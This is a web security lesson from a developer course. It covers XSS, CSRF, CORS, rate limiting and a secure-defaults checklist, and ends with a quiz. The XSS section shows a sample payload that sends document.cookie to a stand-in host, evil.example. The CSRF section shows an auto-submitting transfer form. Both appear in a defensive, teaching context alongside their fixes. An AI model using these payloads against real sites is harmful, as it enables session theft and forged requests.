---
title: Web Security Essentials
minutes: 30
---

Security isn't a feature you add at the end. It's a set of habits. Here are the most common web vulnerabilities, and the habits that prevent them.

## XSS (cross-site scripting)

An attacker gets **their JavaScript** to run on **your** page, usually through user content you display:

```js
// A user sets their name to:  <img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">
profile.innerHTML = user.name;   // ❌ the script runs for everyone who views the profile
profile.textContent = user.name; // ✅ shown as harmless text
```

**Defenses:**
- Use `textContent` (React escapes by default too). Avoid `innerHTML` with user data. If you must render user HTML, sanitize it with [DOMPurify](https://github.com/cure53/DOMPurify).
- Keep sensitive tokens in `HttpOnly` cookies.
- Add a **Content-Security-Policy** header (`helmet` sets a sensible default).

## SQL injection

Covered in the database module. **Always use parameterized queries.** ✅

## CSRF (cross-site request forgery)

A malicious site makes the victim's browser send a request to your site, **with the victim's cookies attached**:

```html
<!-- on evil.example -->
<form action="https://yourbank.com/transfer" method="POST">
  <input name="to" value="attacker"><input name="amount" value="1000">
</form>
<script>document.forms[0].submit()</script>
```

**Defenses:**
- `SameSite=Lax` or `Strict` cookies (they block most cross-site cookie sending).
- Never change data with `GET` requests.
- For high-risk apps, use CSRF tokens, or require a custom header (like `Content-Type: application/json`) that cross-site forms can't send.

## CORS (cross-origin resource sharing)

Browsers block JavaScript on `site-a.com` from reading responses from `api.site-b.com` unless the API allows it. That's the **same-origin policy**, and CORS is how a server opts in:

```js
import cors from 'cors';

app.use(cors({
  origin: ['http://localhost:5173', 'https://myapp.com'],  // ✅ an explicit allowlist
  credentials: true,                                        // allow cookies
}));
```

:::warning CORS is not authentication
CORS only controls which **browsers** may read your responses. curl, Postman and servers ignore it completely. Your API still needs authentication on every route. And never combine `origin: '*'` with credentials.
:::

## Brute force and abuse: rate limiting

```js
import { rateLimit } from 'express-rate-limit';

const loginLimiter = rateLimit({ windowMs: 15 * 60 * 1000, limit: 10 });
app.post('/api/auth/login', loginLimiter, login);
```

## Secure defaults checklist

- [ ] **HTTPS everywhere** (hosting platforms give you this for free)
- [ ] `helmet()` for security headers
- [ ] Validate **all** input on the server (Zod)
- [ ] Parameterized SQL only
- [ ] Hash passwords with bcrypt or argon2
- [ ] `HttpOnly`, `Secure` and `SameSite` cookies
- [ ] Check ownership on every resource (no IDOR)
- [ ] Secrets in environment variables, with `.env` gitignored
- [ ] Generic error messages, with no stack traces sent to clients
- [ ] Rate-limit authentication endpoints
- [ ] Keep dependencies updated: `npm audit`, and Dependabot on GitHub
- [ ] Limit request body sizes: `express.json({ limit: '100kb' })`

## Learn more

- [OWASP Top 10](https://owasp.org/Top10/): the industry's list of the most critical risks
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org): practical, specific guidance
- [PortSwigger Web Security Academy](https://portswigger.net/web-security): free hands-on labs for practicing ethical hacking on deliberately vulnerable apps

:::exercise Security audit
Go through your Notes API with the checklist above. For each item, either fix it or write down why it doesn't apply. Run `npm audit` and update anything flagged as high or critical.
:::

```quiz
? What's the main defense against XSS when displaying user content?
+ Escape the output, for example with textContent instead of innerHTML
- Use HTTPS
- Use CORS
> Treat user content as text, never as HTML or code.

? Does CORS protect your API from being called by curl or a malicious server?
- Yes
+ No, CORS is only enforced by browsers
> Authentication and authorization protect your API. CORS doesn't.

? Which cookie attribute helps most against CSRF?
- HttpOnly
+ SameSite
- Max-Age
> SameSite stops cookies being sent on most cross-site requests.
```
